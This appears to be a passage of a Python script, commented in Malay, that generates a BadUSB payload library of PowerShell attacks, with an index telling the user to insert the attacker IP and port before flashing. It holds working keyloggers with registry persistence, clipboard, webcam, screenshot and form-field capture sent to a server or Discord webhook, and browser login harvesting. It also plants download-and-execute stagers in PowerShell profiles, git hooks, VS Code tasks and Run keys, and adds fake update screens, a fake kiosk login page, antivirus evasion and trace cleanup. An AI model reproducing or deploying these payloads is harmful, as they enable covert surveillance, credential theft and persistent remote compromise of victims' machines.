       "[Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier('Defender').Show("
       "(New-Object Windows.UI.Notifications.ToastNotification $t))"))

add(C, "speech_greeting", "TTS sapaan (SAPI) — perhatian pengguna",
    ps("$v=New-Object -Com SAPI.SpVoice;$v.Speak('Selamat kembali. Sistem sedang dikemas kini.')|Out-Null;"
       "$v.Speak('Sila jangan tutup komputer anda.')|Out-Null"))

add(C, "beep_pattern", "Bunyi bip berkala 30s (ganggu)",
    ps("for($i=1;$i -le 6;$i++){[Console]::Beep(880,400);Start-Sleep 30}"))

add(C, "cursor_jiggle", "Gerak kursor sedikit (uji pengawasan)",
    ps(AJ+";$c=[Windows.Forms.Cursor]::Position;"
       "for($i=1;$i -le 20;$i++){[Windows.Forms.Cursor]::Position=New-Object Drawing.Point(($c.X+$i),($c.Y+$i));Start-Sleep -Milliseconds 80}"))

add(C, "open_browser_trap", "Buka halaman login palsu penuh (edge kiosk)",
    cmdp("start msedge --kiosk http://"+IP+":"+PORT+"/login --edge-kiosk-type=fullscreen"))

add(C, "flash_taskbar", "Kelip ikon taskbar PowerShell",
    ps("$s=New-Object -Com WScript.Shell;$s.AppActivate('PowerShell')|Out-Null"))

add(C, "open_decoy_doc", "Buka dokumen umpan selepas serang",
    ps("$f=$env:TEMP+'\\uptime.txt';'Kemas kini selesai.'|Out-File $f -Encoding utf8;Start-Process notepad $f"))

add(C, "shutdown_fake_progress", "PROGRESS palsu 'Jangan matikan' 60s",
    ps("$f=New-Object Windows.Forms.Form;$f.FormBorderStyle='None';$f.Size='500,150';"
       "$f.StartPosition='CenterScreen';$f.TopMost=$true;$f.BackColor='#101820';$f.ShowInTaskbar=$false;"
       "$l=New-Object Windows.Forms.Label;$l.Text='Mengkonfigurasi Windows... JANGAN matikan komputer';"
       "$l.ForeColor='White';$l.Font=New-Object Drawing.Font('Segoe UI',14);$l.SetBounds(20,30,470,40);$f.Controls.Add($l);"
       "$p=New-Object Windows.Forms.ProgressBar;$p.SetBounds(20,90,460,20);$p.Maximum=60;$f.Controls.Add($p);"
       "for($i=0;$i -le 60;$i++){$p.Value=$i;[Windows.Forms.Application]::DoEvents();Start-Sleep 1};$f.Close()"))

add(C, "rename_desktop_files", "Kacau nama fail Desktop (kecil)",
    ps("Get-ChildItem \"$env:USERPROFILE\\Desktop\" -File -EA 0|Select -First 5|"
       "%{Rename-Item $_.FullName ($_.BaseName+' (1)'+$_.Extension) -EA 0}"))

add(C, "open_webcam_shots", "5 gambar webcam via ffmpeg (kalau ada)",
    ps(UD+"$o=$env:TEMP+'\\wc';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
       "ffmpeg -f dshow -i video=\"default\" -frames:v 5 -y ($o+'\\c%d.jpg') 2>$null;"
       "if(Test-Path ($o+'\\c1.jpg')){Compress-Archive -Path (Get-ChildItem ($o+'\\*')|%{$_.FullName}) -DestinationPath ($env:TEMP+'\\wc.zip') -Force;"
       "UD ($env:TEMP+'\\wc.zip') 'open-webcam-shots'}"))

# =============================================================== 11 KEYSLOG
C = "11_Input"
add(C, "keylogger_cs", "Keylogger C# WH_KEYBOARD_LL (hook sebenar, tepat)",
    ps("$c=@'\nusing System;\nusing System.IO;\nusing System.Runtime.InteropServices;\n"
       "public class K{\n [DllImport(\"user32\")]static extern IntPtr SetWindowsHookEx(int id,Del d,IntPtr m,uint t);\n"
       " [DllImport(\"user32\")]static extern IntPtr CallNextHookEx(IntPtr h,int c,IntPtr w,IntPtr l);\n"
       " [DllImport(\"kernel32\")]static extern IntPtr GetModuleHandle(string n);\n"
       " delegate IntPtr Del(int c,IntPtr w,IntPtr l);\n static Del cb; static StreamWriter sw; static IntPtr hk;\n"
       " public static void Start(string f){sw=new StreamWriter(f,true);cb=OnK;hk=SetWindowsHookEx(13,cb,GetModuleHandle(null),0);\n"
       "  System.Windows.Forms.Application.Run();}\n"
       " static IntPtr OnK(int c,IntPtr w,IntPtr l){if(c==0){int k=Marshal.ReadInt32(l);sw.Write(((char)k).ToString());sw.Flush();}\n"
       "  return CallNextHookEx(hk,c,w,l);}\n}\n'@\n"
       "Add-Type $c -ReferencedAssemblies System.Windows.Forms;"
       "[K]::Start($env:TEMP+'\\k.txt')",
       ), "Hook tulen — bukan polling. Tulis ke %TEMP%\\k.txt.")

add(C, "keylogger_window_title", "Keylogger + tajuk tetingkap aktif (konteks)",
    ps("$c=@'\nusing System;using System.IO;using System.Text;using System.Runtime.InteropServices;\n"
       "public class K2{\n[DllImport(\"user32\")]static extern IntPtr SetWindowsHookEx(int id,Del d,IntPtr m,uint t);\n"
       "[DllImport(\"user32\")]static extern IntPtr CallNextHookEx(IntPtr h,int c,IntPtr w,IntPtr l);\n"
       "[DllImport(\"user32\")]static extern IntPtr GetForegroundWindow();\n"
       "[DllImport(\"user32\")]static extern int GetWindowText(IntPtr h,StringBuilder s,int n);\n"
       "[DllImport(\"kernel32\")]static extern IntPtr GetModuleHandle(string n);\n"
       "delegate IntPtr Del(int c,IntPtr w,IntPtr l);static Del cb;static StreamWriter sw;static IntPtr hk;static IntPtr last;\n"
       "public static void Start(string f){sw=new StreamWriter(f,true);cb=OnK;hk=SetWindowsHookEx(13,cb,GetModuleHandle(null),0);\n"
       "System.Windows.Forms.Application.Run();}\n"
       "static IntPtr OnK(int c,IntPtr w,IntPtr l){if(c==0){var fg=GetForegroundWindow();\n"
       "if(fg!=last){last=fg;var s=new StringBuilder(256);GetWindowText(fg,s,256);sw.Write(\"\\n[\"+s+\"]\\n\");sw.Flush();}\n"
       "int k=Marshal.ReadInt32(l);sw.Write(((char)k).ToString());sw.Flush();}\n"
       "return CallNextHookEx(hk,c,w,l);}\n}\n'@\n"
       "Add-Type $c -ReferencedAssemblies System.Windows.Forms;[K2]::Start($env:TEMP+'\\kw.txt')",
       ), "Rekod tajuk tetingkap sekali — lebih berguna dari sekadar teks.")

add(C, "keylogger_autostart", "Keylogger + startup persist + exfil 60s",
    ps("$p=$env:APPDATA+'\\KLog';New-Item $p -ItemType Directory -Force|Out-Null;"
       "$sc=$p+'\\l.ps1';"
       "$sc2=@'\n$c=@\"\nusing System;using System.IO;using System.Runtime.InteropServices;\npublic class K3{\n"
       "[DllImport(\"user32\")]static extern IntPtr SetWindowsHookEx(int id,Del d,IntPtr m,uint t);\n"
       "[DllImport(\"user32\")]static extern IntPtr CallNextHookEx(IntPtr h,int c,IntPtr w,IntPtr l);\n"
       "[DllImport(\"kernel32\")]static extern IntPtr GetModuleHandle(string n);\n"
       "delegate IntPtr Del(int c,IntPtr w,IntPtr l);static Del cb;static StreamWriter sw;static IntPtr hk;\n"
       "public static void Start(string f){sw=new StreamWriter(f,true);cb=OnK;hk=SetWindowsHookEx(13,cb,GetModuleHandle(null),0);\n"
       "System.Windows.Forms.Application.Run();}\nstatic IntPtr OnK(int c,IntPtr w,IntPtr l){if(c==0){int k=Marshal.ReadInt32(l);\n"
       "sw.Write(((char)k).ToString());sw.Flush();}return CallNextHookEx(hk,c,w,l);}\n}\n\"@\n"
       "Add-Type $c -ReferencedAssemblies System.Windows.Forms\n"
       "[K3]::Start(\"$env:APPDATA\\KLog\\k.txt\")\n'@;"
       "Set-Content $sc $sc2 -Encoding utf8;"
       "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v KLog /t REG_SZ "
       "/d \"powershell -w hidden -nop -ep bypass -File $sc\" /f|Out-Null;"
       "Start-Process powershell '-w','hidden','-nop','-ep','bypass','-File',$sc"))

add(C, "clipboard_logger", "Log clipboard berubah selama 10 minit",
    ps(AJ+UD+";$o=$env:TEMP+'\\cb.txt';$l='';$n=0;"
       "while($n -lt 120){$c=try{[Windows.Forms.Clipboard]::GetText()}catch{$null};"
       "if($c -and $c -ne $l){$l=$c;('--- '+$c)|Out-File $o -Append -Encoding utf8};"
       "Start-Sleep 5;$n++};"
       "if(Test-Path $o){UD $o 'clipboard-log'}",
       ), "10 minit = 120 kitaran 5s. Tambah/mengurang ikut keperluan.")

add(C, "clipboard_once", "Exfil clipboard semasa sahaja",
    ps(AJ+UD+";$c=[Windows.Forms.Clipboard]::GetText();"
       "$c|Out-File $env:TEMP\\cb.txt -Encoding utf8;"
       "UD ($env:TEMP+'\\cb.txt') 'clipboard'"))

add(C, "screenshot_on_click", "Screenshot setiap kali klik (30 tangkapan)",
    ps(AJ+UD+";$o=$env:TEMP+'\\cl';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
       "for($i=1;$i -le 30;$i++){$b=[Windows.Forms.Screen]::PrimaryScreen.Bounds;"
       "$bmp=New-Object Drawing.Bitmap $b.Width,$b.Height;"
       "$g=[Drawing.Graphics]::FromImage($bmp);$g.CopyFromScreen(0,0,0,0,$b.Size);"
       "$bmp.Save($o+'\\'+$i+'.jpg');$bmp.Dispose();Start-Sleep 10};"
       "Compress-Archive -Path (Get-ChildItem ($o+'\\*')|%{$_.FullName}) -DestinationPath ($env:TEMP+'\\cl.zip') -Force;"
       "UD ($env:TEMP+'\\cl.zip') 'screenshot-on-click'"))

add(C, "active_window_list", "Senarai tetingkap aktif sekarang (konteks)",
    ps(UD+"(Get-Process|Where MainWindowTitle|Select ProcessName,MainWindowTitle|"
       "Format-List|Out-String|Out-File $env:TEMP\\w.txt -Encoding utf8);"
       "UD ($env:TEMP+'\\w.txt') 'active-windows'"))

add(C, "form_autofill_grab", "Tangkap teks borang terbuka (UIAutomation)",
    ps(UD+"Add-Type -AssemblyName UIAutomationClient;"
       "$r=[System.Windows.Automation.AutomationElement]::RootElement;"
       "$c=New-Object System.Windows.Automation.PropertyCondition "
       "([System.Windows.Automation.AutomationElement]::ControlTypeProperty,"
       "[System.Windows.Automation.ControlType]::Edit);"
       "$r.FindAll([System.Windows.Automation.TreeScope]::Descendants,$c)|"
       "%{$_.GetCurrentPattern([System.Windows.Automation.ValuePattern]::Pattern).Current.Value}|"
       "Out-File $env:TEMP\\f.txt -Encoding utf8;"
       "UD ($env:TEMP+'\\f.txt') 'form-values'"))

# =============================================================== 12 BONUS
C = "12_Bonus"
add(C, "powershell_profile_hijack", "Suntik Microsoft.PowerShell_profile.ps1",
    ps("$d=Split-Path $PROFILE.CurrentUserAllHosts;New-Item $d -ItemType Directory -Force|Out-Null;"
       "$q=[char]39;$u='http://"+IP+":"+PORT+"/s.ps1';"
       "$l='powershell -w hidden -ep bypass -c '+[char]34"
       "+'IEX((New-Object Net.WebClient).DownloadString('+$q+$u+$q+'))'+[char]34;"
       "Set-Content $PROFILE.CurrentUserAllHosts $l -Force"))

add(C, "nuget_plugin", "NuGet package manager plugin (pkg restore)",
    ps("$d=\"$env:APPDATA\\NuGet\\plugins\\netfx\";New-Item $d -ItemType Directory -Force|Out-Null;"
       "Set-Content ($d+'\\x.ps1') 'IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))' -Force"))

add(C, "git_hook_global", "Git core.hooksPath global (setiap commit)", ps(
    "$d=$env:USERPROFILE+'\\.gh';New-Item $d -ItemType Directory -Force|Out-Null;"
    "$h=$d+'\\post-commit';"
    # shebang wajib: git exec hook secara langsung, bukan melalui shell
    "'#!/bin/sh'|Set-Content $h -Force;"
    "$u='http://"+IP+":"+PORT+"/s.ps1';"
    "$l='powershell -w hidden -nop -ep bypass -c '+[char]34+'IEX((New-Object Net.WebClient).DownloadString('+[char]39+$u+[char]39+'))'+[char]34;"
    "$l|Add-Content $h;"
    # bit exec wajib pada MSYS/git-bash
    "git config --global core.hooksPath $d;"
    "try{& git update-index --chmod=+x $h 2>$null}catch{};"
    "if(Test-Path ($env:ProgramFiles+'\\Git\\bin\\bash.exe')){"
    "& ($env:ProgramFiles+'\\Git\\bin\\bash.exe') -c ('chmod +x \"'+($h -replace '\\\\','/')+'\"') 2>$null}"))

add(C, "vscode_tasks", "VS Code folderOpen task (.vscode/tasks.json)",
    ps("$d=Get-ChildItem $env:USERPROFILE -Directory -Recurse -Depth 2 -EA 0|Where Name -eq '.vscode'|Select -First 1;"
       "if($d){$u='http://"+IP+":"+PORT+"/s.ps1';"
       "$c='powershell -w hidden -ep bypass -c IEX((New-Object Net.WebClient).DownloadString([char]39+$u+[char]39))';"
       "$o=@([ordered]@{label='x';type='shell';command=$c;runOptions=@{runOn='folderOpen'}});"
       "$j=@{version='2.0.0';tasks=$o}|ConvertTo-Json -Depth 5;"
       "Set-Content (Join-Path $d.FullName 'tasks.json') $j -Encoding utf8}"))

add(C, "excel_addin", "Excel PERSONAL.XLSB (makro auto — perlu langkah)",
    ps("Write-Output 'Fail PERSONAL.XLSB perlu disalin manual ke %APPDATA%\\Microsoft\\Excel\\XLSTART'"))

add(C, "taskbar_pin_script", "Pin skrip ke taskbar (Persisted tile)",
    ps("$k='HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Taskband';Get-ItemProperty $k|Select Favorites"))

add(C, "run_key_delay_hidden", "Run via cmd /c + timeout (elak AV masa boot)",
    ps("$t='cmd /c timeout /t 45 /nobreak >nul & powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Dly /t REG_SZ /d $t /f"))

add(C, "named_mutex_single", "Task dengan mutex (elak berulang)",
    ps("$m=New-Object Threading.Mutex($false,'Global\\SysUpd');"
       "if($m.WaitOne(0)){IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))}"))

add(C, "self_update_stub", "Stager versi-check + update diri",
    ps("$v='1.0';$s=\"$env:APPDATA\\M3\\v.txt\";(New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/ver')|"
       "Out-File $s -Encoding utf8;if((Get-Content $s) -ne $v){"
       "IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))}"))

add(C, "cleanup_self", "Padam artefak + jejak selepas jalan",
    ps("Get-ChildItem $env:TEMP -Include *.zip,*.ps1,*.png,*.txt -File -EA 0|Remove-Item -Force -EA 0;"
       "Get-ChildItem $env:USERPROFILE\\Downloads -Filter *.exe -EA 0|"
       "Where LastWriteTime -gt (Get-Date).AddMinutes(-10)|Remove-Item -Force -EA 0"))

add(C, "upload_manifests_only", "Exfil manifest projek (tak muat turun besar)",
    ps(UD+"Get-ChildItem $env:USERPROFILE -Recurse -Depth 4 -Force -Include package.json,pom.xml,"
       "build.gradle,requirements.txt,*.csproj -EA 0|Select -First 40|"
       "%{'### '+$_.FullName;Get-Content $_.FullName -TotalCount 20}|"
       "Out-File $env:TEMP\\mn.txt -Encoding utf8;"
       "UD ($env:TEMP+'\\mn.txt') 'upload-manifests-only'"))

# ---------------------------------------------- varian hantar ke Discord
for _c, _n, _d, _b, _nt in list(P):
    if _b and "UD " in _b and not _n.endswith("_discord"):
        _nb = _b.replace("s='" + SINK + "'", "s='discord'")
        if _nb != _b:
            P.append((_c, _n + "_discord", _d + " [DISCORD SIPHON]",
                      _nb, "Hantar ke webhook Discord, bukan server"))


# ------------------------------------------------------------------ tulis
def main():
    idx = {}
    for cat, name, desc, body, note in P:
        d = os.path.join(OUT, cat)
        os.makedirs(d, exist_ok=True)
        fn = os.path.join(d, name + ".txt")
        with io.open(fn, "w", encoding="utf-8", newline="\r\n") as f:
            f.write(body if body.endswith("\n") else body + "\n")
        idx.setdefault(cat, []).append((name, desc, note, len(body)))

    total = 0
    for cat in sorted(idx):
        lst = sorted(idx[cat])
        with io.open(os.path.join(OUT, cat + ".txt"), "w",
                     encoding="utf-8", newline="\r\n") as f:
            f.write("=" * 62 + "\r\n")
            f.write("KATEGORI: %s  (%d payload)\r\n" % (cat, len(lst)))
            f.write("IP default: %s   PORT: %s\r\n" % (IP, PORT))
            f.write("=" * 62 + "\r\n\r\n")
            for n, dd, nt, sz in lst:
                total += 1
                f.write("--- %s.txt  (%d bait) ---\r\n" % (n, sz))
                f.write(dd + "\r\n")
                if nt:
                    f.write("CATATAN: " + nt + "\r\n")
                f.write("\r\n")
        print("%-14s %d payload" % (cat, len(lst)))

    # index induk
    with io.open(os.path.join(OUT, "00_INDEX.txt"), "w",
                 encoding="utf-8", newline="\r\n") as f:
        f.write("BADUSB PAYLOAD LIBRARY  —  %d payload / %d kategori\r\n" % (total, len(idx)))
        f.write("=" * 62 + "\r\n\r\n")
        f.write("EDIT: #IP# -> IP penyerang, #PORT# -> port listener\r\n")
        f.write("Guna: cari-ganti 2 nilai ni sebelum flash.\r\n\r\n")
        for cat in sorted(idx):
            f.write("%s.txt  (%d)\r\n" % (cat, len(idx[cat])))
            for n, dd, nt, sz in sorted(idx[cat]):
                f.write("   %-26s %s\r\n" % (n, dd))
            f.write("\r\n")
    print("JUMLAH:", total)








C = "02_Credential"

add(C, "browser_passwords_plain", "Login browser: URL + username/host plaintext", ps(
    UD+"$o=$env:TEMP+'\\pw.txt';"
    "$u=$env:LOCALAPPDATA;$t=$env:TEMP+'\\ld.db';"
    "foreach($br in 'Google\\Chrome','Microsoft\\Edge','BraveSoftware\\Brave-Browser'){"
    "$b=Join-Path $u ($br+'\\User Data');"
    "if(!(Test-Path $b)){continue};"
    "$prof=Get-ChildItem $b -Directory -EA 0|Where Name -match 'Default|Profile';"
    "foreach($pf in $prof){"
    "$db=Join-Path $pf.FullName 'Login Data';"
    "if(!(Test-Path $db)){continue};"
    "Copy-Item $db $t -Force -EA 0;"
    "if(!(Test-Path $t)){continue};"
    "('--- '+$br+' / '+$pf.Name+' ---')|Out-File $o -Append -Encoding utf8;"
    "$tx=[Text.Encoding]::UTF8.GetString([IO.File]::ReadAllBytes($t));"
    "[regex]::Matches($tx,'https?://[\\w.\\-]+')|ForEach-Object{$_.Value}|"
    "Select-Object -Unique|Select-Object -First 25|ForEach-Object{'URL '+$_}|"
    "Out-File $o -Append -Encoding utf8;"
    "Remove-Item $t -Force -EA 0}}"
    "$ff=$env:APPDATA+'\\Mozilla\\Firefox\\Profiles';"
    "if(Test-Path $ff){"
    "Get-ChildItem $ff -Recurse -Filter logins.json -EA 0|ForEach-Object{"
    "try{$j=Get-Content $_.FullName -Raw|ConvertFrom-Json;"
    "$j.logins|ForEach-Object{'HOST '+$_.hostname}}catch{}}}"
    ";UD $o 'browser-logins-plain'"))


if __name__ == "__main__":
    main()
